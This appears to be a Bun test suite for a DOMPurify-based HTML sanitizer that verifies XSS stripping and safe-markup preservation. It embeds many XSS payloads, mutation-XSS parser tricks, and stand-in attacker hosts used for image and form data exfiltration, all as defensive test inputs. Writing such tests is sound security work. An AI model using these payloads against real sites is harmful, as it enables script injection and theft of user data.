/**
 * Tests for src/core/sanitize.ts — DOMPurify richtext sanitization
 *
 * Verifies that sanitizeRichtext() correctly strips malicious HTML while
 * preserving safe formatting markup.
 *
 * These tests confirm the trust boundary enforced at the Properties Panel
 * (Task #261 / Security Auditor Contribution #368). The publisher's
 * escapeProps() passes richtext props through unescaped — this utility is
 * the sole sanitization point before values reach the publisher.
 *
 * @see src/core/sanitize.ts
 * @see src/core/publisher/render.ts — escapeProps() richtext passthrough
 * @see Task #261 — Enforce DOMPurify at Properties Panel boundary
 */

import { describe, it, expect } from 'bun:test'
import { sanitizeRichtext, isRichtextPropKey, PLAIN_TEXT_CONFIG, RICHTEXT_CONTENT_CONFIG } from '@core/sanitize'

// ---------------------------------------------------------------------------
// XSS prevention — the core contract
// ---------------------------------------------------------------------------

describe('sanitizeRichtext() — XSS prevention', () => {
  it('strips <script> tags entirely', () => {
    const result = sanitizeRichtext('<script>alert(1)</script>')
    expect(result).not.toContain('<script>')
    expect(result).not.toContain('alert(1)')
  })

  it('strips onclick and other event handler attributes', () => {
    const result = sanitizeRichtext('<p onclick="alert(1)">Click me</p>')
    expect(result).not.toContain('onclick')
    expect(result).not.toContain('alert(1)')
    // The text content is preserved
    expect(result).toContain('Click me')
  })

  it('strips onerror attribute on img tags', () => {
    const result = sanitizeRichtext('<img src=x onerror=alert(1)>')
    expect(result).not.toContain('onerror')
    expect(result).not.toContain('alert(1)')
  })

  it('strips javascript: href on anchor tags', () => {
    const result = sanitizeRichtext('<a href="javascript:alert(1)">Click</a>')
    expect(result).not.toContain('javascript:')
    // Anchor element itself may be preserved with href removed or sanitized
    expect(result).toContain('Click')
  })

  it('strips data: href on anchor tags', () => {
    const result = sanitizeRichtext('<a href="data:text/html,<script>alert(1)</script>">x</a>')
    expect(result).not.toContain('data:text/html')
    expect(result).toContain('x')
  })

  it('strips <iframe> elements', () => {
    const result = sanitizeRichtext('<iframe src="https://evil.com"></iframe>')
    expect(result).not.toContain('<iframe')
    expect(result).not.toContain('evil.com')
  })

  it('strips <object> and <embed> elements', () => {
    expect(sanitizeRichtext('<object data="evil.swf"></object>')).not.toContain('<object')
    expect(sanitizeRichtext('<embed src="evil.swf">')).not.toContain('<embed')
  })

  it('strips <form> elements (prevents CSRF via richtext)', () => {
    const result = sanitizeRichtext('<form action="https://evil.com/steal"><input name="data"><button>Submit</button></form>')
    expect(result).not.toContain('<form')
    expect(result).not.toContain('evil.com')
  })

  it('strips SVG with onload handler', () => {
    const result = sanitizeRichtext('<svg onload="alert(1)"><circle r="10"/></svg>')
    expect(result).not.toContain('onload')
    expect(result).not.toContain('alert(1)')
  })

  it('strips <style> tags (prevents CSS injection)', () => {
    const result = sanitizeRichtext('<style>body { background: url(javascript:alert(1)) }</style>')
    expect(result).not.toContain('<style>')
    expect(result).not.toContain('javascript:')
  })
})

// ---------------------------------------------------------------------------
// Safe markup preservation — what SHOULD survive
// ---------------------------------------------------------------------------

describe('sanitizeRichtext() — safe markup preservation', () => {
  it('keeps the default profile image-free (AI chat renderer, admin surfaces)', () => {
    for (const src of ['https://attacker.example/?d=secret', '/uploads/a.png']) {
      const html = sanitizeRichtext(`<p>Hi</p><img src="${src}"><figure><figcaption>c</figcaption></figure>`)
      expect(html).not.toContain('<img')
      expect(html).not.toContain('attacker')
      expect(html).not.toContain('<figure')
      expect(html).toContain('<p>Hi</p>')
    }
  })

  it('preserves safe images and captions across repeated content sanitization', () => {
    const input = '<figure><p><img src="/uploads/photo name.jpg?q=1&amp;v=2" alt="A &amp; B" title="Photo" width="320" height="200" loading="lazy" decoding="async"></p><figcaption>Caption</figcaption></figure>'
    const html = sanitizeRichtext(input, RICHTEXT_CONTENT_CONFIG)
    expect(html).toBe(input)
    expect(sanitizeRichtext(html, RICHTEXT_CONTENT_CONFIG)).toBe(html)
    for (const src of ['https://example.com/a.jpg', 'http://example.com/a.jpg', './photo.jpg', '../photo.jpg', 'photo.jpg']) {
      expect(sanitizeRichtext(`<img src="${src}">`, RICHTEXT_CONTENT_CONFIG)).toContain(`src="${src}"`)
    }
  })

  it('removes unsafe image sources and executable markup', () => {
    for (const src of [
      'javascript:alert(1)', 'vbscript:msgbox(1)', 'data:image/png;base64,AAAA',
      'data:image/svg+xml;base64,AAAA', 'blob:https://example.com/id', 'file:///a',
      'mailto:a@example.com', 'tel:123', 'JaVaScRiPt:alert(1)', 'jav&#97;script:alert(1)',
      '&#1;javascript:alert(1)', 'java&#9;script:alert(1)', 'java&#10;script:alert(1)',
      '//evil.example/a', '/\\evil.example/a', '\\evil.example/a', '&#1;//evil.example/a',
      '/&#9;/evil.example/a', 'https:\\evil.example/a',
    ]) {
      expect(sanitizeRichtext(`<img src="${src}" onerror="alert(1)" onload="alert(1)" style="color:red" srcset="/a 2x" data-x="x">`, RICHTEXT_CONTENT_CONFIG)).toBe('<img>')
    }
    const html = sanitizeRichtext('<svg><foreignObject><img src="/a" onerror="alert(1)"></foreignObject></svg><form><input></form><script>alert(1)</script>', RICHTEXT_CONTENT_CONFIG)
    expect(html).toBe('')
  })

  it('preserves tables and dividers across repeated content sanitization', () => {
    const input = '<p>Before</p><hr><table><caption>Totals</caption>'
      + '<thead><tr><th scope="col" align="left">Name</th><th colspan="2" align="center">Qty</th></tr></thead>'
      + '<tbody><tr><td rowspan="2" align="right">A</td><td>1</td><td>2</td></tr></tbody>'
      + '<tfoot><tr><td colspan="3">Sum</td></tr></tfoot></table>'
    const html = sanitizeRichtext(input, RICHTEXT_CONTENT_CONFIG)
    expect(html).toBe(input)
    expect(sanitizeRichtext(html, RICHTEXT_CONTENT_CONFIG)).toBe(html)
  })

  it('keeps tables and dividers out of the default profile', () => {
    const html = sanitizeRichtext('<p>Hi</p><hr><table><tbody><tr><td align="center">cell</td></tr></tbody></table>')
    expect(html).not.toMatch(/<hr|<table|<tbody|<tr|<td|align/)
    expect(html).toContain('<p>Hi</p>')
  })

  it('strips event handlers, styles and URL attributes from every table element', () => {
    for (const tag of ['table', 'caption', 'thead', 'tbody', 'tfoot', 'tr', 'th', 'td']) {
      const hostile = `<${tag} onclick="alert(1)" onmouseover="alert(1)" style="position:fixed;background:url(//evil.example/x)"`
        + ' background="javascript:alert(1)" bgcolor="red" data-x="1" width="9999" height="9999" srcset="/a 2x" poster="/a" formaction="/a">'
      const table = { table: hostile, caption: `<table>${hostile}`, thead: `<table>${hostile}`, tbody: `<table>${hostile}`, tfoot: `<table>${hostile}`, tr: `<table><tbody>${hostile}`, th: `<table><tbody><tr>${hostile}`, td: `<table><tbody><tr>${hostile}` }[tag]
      const html = sanitizeRichtext(`${table}x</table>`, RICHTEXT_CONTENT_CONFIG)
      expect(html).toContain(`<${tag}>`)
      expect(html).not.toMatch(/onclick|onmouseover|style|background|bgcolor|data-x|javascript:|evil\.example|width|height|srcset|poster|formaction/)
    }
    expect(sanitizeRichtext('<hr onclick="alert(1)" style="color:red" size="50" color="red">', RICHTEXT_CONTENT_CONFIG)).toBe('<hr>')
    expect(sanitizeRichtext('<hr width="9999" height="9999"><p width="9999">p</p><img src="/a.jpg" width="320" height="200">', RICHTEXT_CONTENT_CONFIG))
      .toBe('<hr><p>p</p><img src="/a.jpg" width="320" height="200">')
  })

  it('removes scripts, script links and unsafe images inside a table cell', () => {
    const html = sanitizeRichtext(
      '<table><tbody><tr><td>one<script>alert(1)</script><a href="javascript:alert(2)">link</a>'
      + '<img src="data:image/png;base64,AAAA" onerror="alert(3)"><iframe src="https://evil.example"></iframe>'
      + '<style>td{position:fixed}</style><svg onload="alert(4)"></svg><form><input></form></td></tr></tbody></table>',
      RICHTEXT_CONTENT_CONFIG,
    )
    expect(html).toBe('<table><tbody><tr><td>one<a>link</a><img></td></tr></tbody></table>')
  })

  it('keeps cell attributes only on cells and only with the values a table needs', () => {
    const kept = '<table><tbody><tr><th scope="row" colspan="2" rowspan="3" align="center">h</th><td colspan="12" align="right">d</td></tr></tbody></table>'
    expect(sanitizeRichtext(kept, RICHTEXT_CONTENT_CONFIG)).toBe(kept)
    for (const attribute of [
      'align="justify"', 'align="javascript:alert(1)"', 'align="center;position:fixed"', 'align=""',
      'colspan="0"', 'colspan="-1"', 'colspan="1e9"', 'colspan="99999"', 'colspan="2 onclick=alert(1)"',
      'rowspan="0"', 'rowspan="x"', 'rowspan="65535"',
      'scope="javascript:alert(1)"', 'scope="page"',
    ]) {
      expect(sanitizeRichtext(`<table><tbody><tr><th ${attribute}>h</th></tr></tbody></table>`, RICHTEXT_CONTENT_CONFIG))
        .toBe('<table><tbody><tr><th>h</th></tr></tbody></table>')
    }
    // `scope` belongs to header cells.
    expect(sanitizeRichtext('<table><tbody><tr><td scope="row">d</td></tr></tbody></table>', RICHTEXT_CONTENT_CONFIG))
      .toBe('<table><tbody><tr><td>d</td></tr></tbody></table>')
    // None of them reaches an element that is not a cell.
    expect(sanitizeRichtext(
      '<p align="center" colspan="2">p</p><div align="right" rowspan="2" scope="row">d</div><img src="/a.jpg" align="left"><hr align="left">'
      + '<table align="center"><tbody align="center"><tr align="center" colspan="2"><td>c</td></tr></tbody></table>',
      RICHTEXT_CONTENT_CONFIG,
    )).toBe('<p>p</p><div>d</div><img src="/a.jpg"><hr><table><tbody><tr><td>c</td></tr></tbody></table>')
  })

  it('sanitizes deeply nested tables at every level', () => {
    const depth = 60
    const open = '<table onclick="alert(1)" style="color:red" background="javascript:alert(1)"><tbody><tr><td onclick="alert(1)" style="color:red">'
    const html = sanitizeRichtext(
      `${open.repeat(depth)}<script>alert(1)</script><a href="javascript:alert(1)">deep</a>${'</td></tr></tbody></table>'.repeat(depth)}`,
      RICHTEXT_CONTENT_CONFIG,
    )
    expect(html).toBe(`${'<table><tbody><tr><td>'.repeat(depth)}<a>deep</a>${'</td></tr></tbody></table>'.repeat(depth)}`)
    expect(sanitizeRichtext(html, RICHTEXT_CONTENT_CONFIG)).toBe(html)
  })

  it('does not let table parsing quirks carry markup out of a table', () => {
    for (const input of [
      // Foster parenting moves stray content in front of the table.
      '<table><img src="x" onerror="alert(1)"><tr><td>a</td></tr></table>',
      '<table><tr><td>a</td></tr><script>alert(1)</script></table>',
      '<table><a href="javascript:alert(1)">x</a><tr><td>a</td></tr></table>',
      // Foreign content and raw text elements around table markup.
      '<svg><table><tr><td><style><img src=x onerror=alert(1)></style></td></tr></table></svg>',
      '<math><mtext><table><mglyph><style><img src=x onerror=alert(1)></style></mglyph></table></mtext></math>',
      '<table><tr><td><noscript><p title="</noscript><img src=x onerror=alert(1)>"></noscript></td></tr></table>',
      '<table><tr><td><template><script>alert(1)</script></template></td></tr></table>',
      '<table><caption><select><option><img src=x onerror=alert(1)></option></select></caption></table>',
    ]) {
      const html = sanitizeRichtext(input, RICHTEXT_CONTENT_CONFIG)
      expect(html).not.toMatch(/onerror|<script|javascript:|alert\(|<style|<svg|<math|<template|<select|<noscript/)
      expect(sanitizeRichtext(html, RICHTEXT_CONTENT_CONFIG)).toBe(html)
    }
  })

  it('keeps video and other embeds out of content', () => {
    const html = sanitizeRichtext(
      '<p>Hi</p><video controls src="/uploads/a.mp4" poster="/p.jpg" autoplay><source src="/uploads/a.webm"><track src="/t.vtt"></video>'
      + '<audio src="/a.mp3"></audio><iframe src="https://www.youtube.com/embed/x"></iframe><embed src="/a.swf"><object data="/a.swf"></object>',
      RICHTEXT_CONTENT_CONFIG,
    )
    expect(html).toBe('<p>Hi</p>')
  })

  it('preserves plain text unchanged', () => {
    const result = sanitizeRichtext('Hello, World!')
    expect(result).toBe('Hello, World!')
  })

  it('preserves <strong> and <em> formatting tags', () => {
    const result = sanitizeRichtext('<strong>Bold</strong> and <em>italic</em>')
    expect(result).toContain('<strong>Bold</strong>')
    expect(result).toContain('<em>italic</em>')
  })

  it('preserves <p> tags', () => {
    const result = sanitizeRichtext('<p>First paragraph</p><p>Second paragraph</p>')
    expect(result).toContain('<p>First paragraph</p>')
    expect(result).toContain('<p>Second paragraph</p>')
  })

  it('preserves <ul>/<ol>/<li> list elements', () => {
    const result = sanitizeRichtext('<ul><li>Item 1</li><li>Item 2</li></ul>')
    expect(result).toContain('<ul>')
    expect(result).toContain('<li>Item 1</li>')
    expect(result).toContain('<li>Item 2</li>')
  })

  it('preserves <a> href with safe HTTPS URL', () => {
    const result = sanitizeRichtext('<a href="https://example.com">Link</a>')
    expect(result).toContain('href="https://example.com"')
    expect(result).toContain('Link')
  })

  it('adds rel="noopener noreferrer" and target="_blank" to all links', () => {
    for (const href of ['https://example.com', '/about', '#top']) {
      const result = sanitizeRichtext(`<a href="${href}">Link</a>`)
      expect(result).toContain('rel="noopener noreferrer"')
      expect(result).toContain('target="_blank"')
    }
  })

  it('opens only links to another site in a new tab for published content', () => {
    const stay = ['/about', 'about', '#top', '?page=2', 'mailto:hi@example.com', 'tel:+1', '']
    for (const href of stay) {
      expect(sanitizeRichtext(`<a href="${href}">Link</a>`, RICHTEXT_CONTENT_CONFIG)).toBe(`<a href="${href}">Link</a>`)
    }
    const leave = ['https://example.com', 'HTTP://example.com', '//example.com/x', '/\\example.com/x', ' https://example.com']
    for (const href of leave) {
      const result = sanitizeRichtext(`<a href="${href}">Link</a>`, RICHTEXT_CONTENT_CONFIG)
      expect(result).toContain('target="_blank"')
      expect(result).toContain('rel="noopener noreferrer"')
    }
  })

  it('keeps and guards a target the published markup set itself', () => {
    for (const target of ['_blank', 'preview']) {
      const result = sanitizeRichtext(`<a href="/terms" target="${target}" rel="opener">Terms</a>`, RICHTEXT_CONTENT_CONFIG)
      expect(result).toContain(`target="${target}"`)
      expect(result).toContain('rel="noopener noreferrer"')
    }
  })

  it('preserves <br> line breaks', () => {
    const result = sanitizeRichtext('Line 1<br>Line 2')
    expect(result).toContain('<br>')
    expect(result).toContain('Line 1')
    expect(result).toContain('Line 2')
  })

  it('preserves <h1>–<h3> headings', () => {
    const result = sanitizeRichtext('<h1>Title</h1><h2>Subtitle</h2>')
    expect(result).toContain('<h1>Title</h1>')
    expect(result).toContain('<h2>Subtitle</h2>')
  })

  it('handles empty string gracefully', () => {
    expect(sanitizeRichtext('')).toBe('')
    expect(sanitizeRichtext(null)).toBe('')
    expect(sanitizeRichtext(undefined)).toBe('')
  })

  it('handles non-string values by stringifying them', () => {
    // Numbers should become their string representation
    expect(sanitizeRichtext(42)).toBe('42')
  })
})

// ---------------------------------------------------------------------------
// PLAIN_TEXT_CONFIG — for meta/title fields
// ---------------------------------------------------------------------------

describe('sanitizeRichtext() with PLAIN_TEXT_CONFIG', () => {
  it('strips ALL HTML tags, returning plain text only', () => {
    const result = sanitizeRichtext('<strong>Hello</strong> <em>World</em><img src="/uploads/a.png">', PLAIN_TEXT_CONFIG)
    expect(result).not.toContain('<strong>')
    expect(result).not.toContain('<em>')
    expect(result).not.toContain('<img')
    expect(result).toContain('Hello')
    expect(result).toContain('World')
  })

  it('strips XSS payloads in plain-text mode', () => {
    const result = sanitizeRichtext('<script>alert(1)</script> innocent text', PLAIN_TEXT_CONFIG)
    expect(result).not.toContain('<script>')
    expect(result).not.toContain('alert(1)')
    expect(result).toContain('innocent text')
  })
})

describe('sanitizeRichtext() in server runtime', () => {
  it('imports without DOM globals and removes executable content', () => {
    const result = Bun.spawnSync({
      cmd: [
        process.execPath,
        '-e',
        `
          const { sanitizeRichtext } = await import('./src/core/sanitize.ts')
          const sanitized = sanitizeRichtext('<script>alert(1)</script><img src=/a onerror=alert(2)><p>Safe</p>')
          if (sanitized.includes('<script') || sanitized.includes('alert(1)') || sanitized.includes('<img')) {
            throw new Error('unsafe fallback: ' + sanitized)
          }
          if (!sanitized.includes('Safe')) {
            throw new Error('lost safe text: ' + sanitized)
          }
        `,
      ],
      stdout: 'pipe',
      stderr: 'pipe',
    })

    if (result.exitCode !== 0) {
      const stderr = new TextDecoder().decode(result.stderr)
      throw new Error(stderr)
    }
  })

  it('preserves safe richtext through the explicit server sanitizer without DOM globals', () => {
    const result = Bun.spawnSync({
      cmd: [
        process.execPath,
        '-e',
        `
          await import('./server/richtextSanitizer.ts')
          if ('window' in globalThis || 'document' in globalThis) {
            throw new Error('server sanitizer installed DOM globals')
          }
          const { sanitizeRichtext } = await import('./src/core/sanitize.ts')
          const sanitized = sanitizeRichtext('<p><strong>Safe</strong> <a href="https://example.com">Link</a></p>')
          if (!sanitized.includes('<strong>Safe</strong>')) {
            throw new Error('lost richtext formatting: ' + sanitized)
          }
          if (!sanitized.includes('rel="noopener noreferrer"')) {
            throw new Error('lost safe link attributes: ' + sanitized)
          }
        `,
      ],
      stdout: 'pipe',
      stderr: 'pipe',
    })

    if (result.exitCode !== 0) {
      const stderr = new TextDecoder().decode(result.stderr)
      throw new Error(stderr)
    }
  })

  // GHSA-jg75-xjf8-vvf8: the previous backend (happy-dom) stopped DOMPurify's
  // node walk at the first removed node, so a disallowed element followed by a `<script>` shipped the script
  // unsanitized. Run through the real server sanitizer in a clean process so
  // the ambient happy-dom test DOM cannot mask the production backend.
  it('sanitizes siblings that follow a removed node (no NodeIterator skip)', () => {
    const result = Bun.spawnSync({
      cmd: [
        process.execPath,
        '-e',
        `
          await import('./server/richtextSanitizer.ts')
          const { sanitizeRichtext } = await import('./src/core/sanitize.ts')
          const vectors = [
            '<input><script>alert(1)</script>',
            '<input><img src=y onerror=alert(1)>',
            '<input><svg onload=alert(1)>',
          ]
          for (const v of vectors) {
            const out = sanitizeRichtext(v)
            if (out.includes('<script') || out.includes('onerror') || out.includes('onload') || out.includes('<svg')) {
              throw new Error('sibling-skip XSS survived: ' + JSON.stringify(out))
            }
          }
          const kept = sanitizeRichtext('<input><p>Text stays.</p>')
          if (!kept.includes('Text stays.')) {
            throw new Error('lost content after a removed node: ' + kept)
          }
        `,
      ],
      stdout: 'pipe',
      stderr: 'pipe',
    })

    if (result.exitCode !== 0) {
      const stderr = new TextDecoder().decode(result.stderr)
      throw new Error(stderr)
    }
  })
})

// ---------------------------------------------------------------------------
// isRichtextPropKey — prop key detection
// ---------------------------------------------------------------------------

describe('isRichtextPropKey()', () => {
  it('returns true for "richtext"', () => {
    expect(isRichtextPropKey('richtext')).toBe(true)
  })

  it('returns true for "html"', () => {
    expect(isRichtextPropKey('html')).toBe(true)
  })

  it('returns true for keys ending in "html" (e.g. "bodyHtml")', () => {
    expect(isRichtextPropKey('bodyHtml')).toBe(true)
    expect(isRichtextPropKey('descriptionHtml')).toBe(true)
  })

  it('returns true for keys ending in "richtext" (e.g. "contentRichtext")', () => {
    expect(isRichtextPropKey('contentRichtext')).toBe(true)
  })

  it('returns false for plain string prop keys', () => {
    expect(isRichtextPropKey('text')).toBe(false)
    expect(isRichtextPropKey('label')).toBe(false)
    expect(isRichtextPropKey('href')).toBe(false)
    expect(isRichtextPropKey('color')).toBe(false)
  })

  it('is case-insensitive', () => {
    expect(isRichtextPropKey('HTML')).toBe(true)
    expect(isRichtextPropKey('RichText')).toBe(true)
  })
})
